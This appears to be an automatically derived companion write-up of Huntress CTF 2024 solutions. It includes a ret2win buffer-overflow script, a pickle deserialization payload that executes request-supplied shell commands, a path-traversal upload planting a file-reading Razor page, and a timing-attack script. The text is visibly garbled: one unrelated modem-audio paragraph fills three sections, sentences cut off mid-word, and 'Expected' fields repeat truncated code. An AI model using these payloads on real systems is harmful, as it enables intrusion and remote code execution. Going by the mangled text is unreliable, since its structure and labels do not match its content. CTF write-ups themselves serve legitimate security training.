# Huntress CTF 2024

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-04BFEB379AA9C3BB`
> Repository: ChrisPritchard/ctf-writeups
> Original path: misc-ctf/huntress2024.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/misc-ctf/huntress2024.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** Misc CTF
**Difficulty:** 

## Description

A wav file is provided, which if played will be a screeching noise recognisable as demodulated audio (e.g. modem data). On linux the tool minimodem can decode the message which contains the flag: minimodem --rx --ascii -f transmissions.wav 1200

## Concept

A wav file is provided, which if played will be a screeching noise recognisable as demodulated audio (e.g. modem data). On linux the tool minimodem can decode the message which contains the flag: minimodem --rx --ascii -f transmissions.wav 1200

## Objective

A wav file is provided, which if played will be a screeching noise recognisable as demodulated audio (e.g. modem data). On linux the tool minimodem can decode the message which contains the flag: minimodem --rx --ascii -f transmissions.wav 1200

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- That's Life
- That's Life (command 2)
- Ping Me
- Sekiro

## Tools

nmap, burpsuite, curl, netcat, python, pwntools, gdb, strings, file, foremost, tshark, cyberchef, dcode, ghidra, dig

## Phases

### analysis: That's Life

Tools used: GDB with GEF, IDA Free and a little gorekt redress/binary ninja for context gathering. A website gives a download called gameoflife, go binary that will run Conway's Game of Life in the terminal. Each iteration it saves the game state to a file called game_state.pb, and uploading this to the website will result in the flag if the state is correct. Though not explained, there are 12 cells in the state that must be both alive and the right colour for it to be a winning state, and this

Documented artifact:
set {char} 0x563d2d = 0x31
set {char} 0x563d2e = 0xc0
set {char} 0x563d2f = 0x90
set {char} 0x563d30 = 0x90

**Expected:** package main

import (
    "log"
    "os"

    "google.golang.org/protobuf/proto"
    "thatslife/pb"
)

var aliveCells = [][3]int{
    {10, 15, 31}, {20, 25, 32}, {30, 35, 33}, {40, 45, 34}, {25, 50, 35},
    {5, 55, 36}, {15, 60, 37}, {35, 65, 31}, {45, 70, 32}, {0, 75, 33},
    {1, 80, 34}, {2, 85, 35},
}

func main() {
    grid := &pb.Grid{
        Width:  400,
        Height: 50,
        Rows:   make([]*pb.CellRow, 50),
    }

    for i := 0; i < int(grid.Height); i++ {
        row := &pb.CellRow{
            Cells: make([]*pb.Cell, grid.Width),
        }
        for j := 0; j < int(grid.Width); j++ {
            row.Cells[j] = &pb.Cell{Alive: false, Color: 0}
        }
        grid.Rows[i] = row
    }

    for _, coord := range aliveCells {
        row := coord[0]
        col := coord[1]
        val := coord[2]
        if row < int(grid.Height) && col < int(grid.Width) {
            grid.Rows[row].Cells[col].Alive = true
            grid.Rows[row].Cells[col].Color = int32(val)

### analysis: That's Life (command 2)

Tools used: GDB with GEF, IDA Free and a little gorekt redress/binary ninja for context gathering. A website gives a download called gameoflife, go binary that will run Conway's Game of Life in the terminal. Each iteration it saves the game state to a file called game_state.pb, and uploading this to the website will result in the flag if the state is correct. Though not explained, there are 12 cells in the state that must be both alive and the right colour for it to be a winning state, and this

Documented artifact:
syntax = "proto3";

package pb;

message Cell {
  bool alive = 1;
  int32 color = 2;
}

message CellRow {
  repeated Cell cells = 1;
}

message Grid {
  int32 width = 1;
  int32 height = 2;
  repeated CellRow rows = 3;
}

**Expected:** package main

import (
    "log"
    "os"

    "google.golang.org/protobuf/proto"
    "thatslife/pb"
)

var aliveCells = [][3]int{
    {10, 15, 31}, {20, 25, 32}, {30, 35, 33}, {40, 45, 34}, {25, 50, 35},
    {5, 55, 36}, {15, 60, 37}, {35, 65, 31}, {45, 70, 32}, {0, 75, 33},
    {1, 80, 34}, {2, 85, 35},
}

func main() {
    grid := &pb.Grid{
        Width:  400,
        Height: 50,
        Rows:   make([]*pb.CellRow, 50),
    }

    for i := 0; i < int(grid.Height); i++ {
        row := &pb.CellRow{
            Cells: make([]*pb.Cell, grid.Width),
        }
        for j := 0; j < int(grid.Width); j++ {
            row.Cells[j] = &pb.Cell{Alive: false, Color: 0}
        }
        grid.Rows[i] = row
    }

    for _, coord := range aliveCells {
        row := coord[0]
        col := coord[1]
        val := coord[2]
        if row < int(grid.Height) && col < int(grid.Width) {
            grid.Rows[row].Cells[col].Alive = true
            grid.Rows[row].Cells[col].Color = int32(val)

### analysis: Ping Me

The file provided is obfuscated vbs, I decoded it with the following script (run with cscript.exe deobs.vbs ping_me.vbs > res.vbs): The result is a script that pings 10 IP addresses - the octets are decimal ascii characters. E.g. the first IP is {target_ip} which is flag: 102 is decimal ascii for f.

Documented artifact:
Option Explicit

Function Defuscator(vbs)
    Dim t
    t = InStr(1, vbs, "Execute", 1)
    t = Mid(vbs, t + Len("Execute")) 
    t = Eval(t)
    Defuscator = t
End Function

Dim fso, i
Const ForReading = 1
Set fso = CreateObject("Scripting.FileSystemObject")
For i = 0 To WScript.Arguments.Count - 1
    Dim FileName
    FileName = WScript.Arguments(i)
    Dim MyFile
    Set MyFile = fso.OpenTextFile(FileName, ForReading)
    Dim vbs
    vbs = MyFile.ReadAll    
    WScript.Echo Defuscator(vbs)
    MyFile.Close
Next
Set fso = Nothing

**Expected:** The result is a script that pings 10 IP addresses - the octets are decimal ascii characters.

### analysis: Sekiro

A fairly fun challenge: a server is provided to connect to Sekiro/Anime themed. You are presented with the actions of your opponent (strike, block, advance, retreat) and must respond with the correct counter action (respectively block, advanced, retreat and strike). There is a short delay before the first challenge, then sets of four where you have decreasing time to respond (a few seconds in the first block, possibly impossible in the second and third). An expect script can solve this, run with

```bash
#!/usr/bin/expect

set timeout -1
spawn nc challenge.ctf.games 30301
while {1} {
    expect {
        "Opponent move: advance" {
            send "retreat\n"
        }
        "Opponent move: block" {
            send "advance\n"
        }
        "Opponent move: strike" {
            send "block\n"
        }
        "Opponent move: retreat" {
            send "strike\n"
        }
        default {
        }
    }
}
```

### analysis: Time will tell

The script for the server is provided, and simulates a proper python timing attack (python string comparison is o(n)). To beat, testing all possible characters and picking the one that takes 0.1 seconds longer than the others will allow you to build up the solution. I used the following script:

```python
import time

from operator import itemgetter
from pwn import *

TOKEN_SIZE = 8

def find_next_character(base, conn):
    timings = []

    print("Trying to find the character at position %s with prefix %r" % ((len(base) + 1), base))
    for _, character in enumerate("0123456789abcdef"):
        before = time.perf_counter()
        conn.sendline(base + character + "0" * (TOKEN_SIZE - len(base) - 1))
        data = conn.recvline()
        if b"Well done" in data:
            print(data)
            exit(0)
        after = time.perf_counter()
        timings.append({'character': character, 'timing': after - before})

    found_character = list(sorted(timings, key=itemgetter('timing'), reverse=True))[0]

    print("Found character at position %s: %r" % ((len(base) + 1), found_character['character']))
    return found_character['character']

def main():

    conn = remote(b'challenge.ctf.games', 31490)
    print(conn.recvuntil(": "))

    base = ''

    while len(base) != TOKEN_SIZE:
        next_character = find_next_character(base, conn)
        base += next_character
        print("\n\n", end="")

if __name__ == '__main__':
    main()
```

### analysis: Baby Buffer Overflow - 32bit

The source for a 32 bit ret2win binary is provided. A overflow buffer of 28 characters and then the address of the target function will give a shell, e.g. (using pwntools):

```python
from pwn import *

conn = remote('challenge.ctf.games', 31647)
data = conn.recvuntil("Gimme some data!")
print(data)

payload = b"\x41"*28 + b"\xf5\x91\x04\x08\x00"
conn.sendline(payload)

conn.interactive()
```

### analysis: MOVEable

The source for the app is provided, a flask app. It can help to run this locally: the site has a few problems. First it uses 'executescript' when performing its login check, which cannot return rows and so logging in convetionally is impossible. Second, the sites main functionality is downloading files however the code to send a downloaded file is incorrect for this flask version, so that functionality cannot work. The trick to this one is two fold: the executescript used for logging in can take

```python
import pickle
import base64
import os

class RCE:
    def __reduce__(self):
        cmd = ('import os;flash(os.popen(request.args.get("cmd")).read())')
        return exec, (cmd,)

if __name__ == '__main__':
    pickled = pickle.dumps(RCE())
    print(base64.urlsafe_b64encode(pickled))
```

**Expected:** return rows and so logging in convetionally is impossible.

### analysis: Zippy

A website where you can upload files. Proudly claims its razor pages with runtime compilation. The browse page takes absolute paths, and you can enumerate the server finding /app/flag.txt and /app/Pages/ where the cshtml razor pages are. The upload functionality doesn't restrict file type, and the 'ID' form field is appended as a directory name to /app/wwwroot/uploads/ (e.g. id 1 would make this /uploads/1/). The JS of the page will prevent path traversal but disabling this or using burp repeate

Documented artifact:
{"accountId":"../../Pages/","accountName":"test","fileName":"Privacy.cshtml","fileContent":.....

### analysis: Zippy (command 2)

A website where you can upload files. Proudly claims its razor pages with runtime compilation. The browse page takes absolute paths, and you can enumerate the server finding /app/flag.txt and /app/Pages/ where the cshtml razor pages are. The upload functionality doesn't restrict file type, and the 'ID' form field is appended as a directory name to /app/wwwroot/uploads/ (e.g. id 1 would make this /uploads/1/). The JS of the page will prevent path traversal but disabling this or using burp repeate

Documented artifact:
@page

    
    
    Flag Display

    Flag Display
    
        Contents of the flag file:
        
            @{
                var filePath = "/app/flag.txt";
                string fileContent;

                if (System.IO.File.Exists(filePath))
                {
                    fileContent = System.IO.File.ReadAllText(filePath);
                }
                else
                {
                    fileContent = "File not found.";
                }

                @fileContent
            }

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `misc-ctf/huntress2024.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/misc-ctf/huntress2024.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
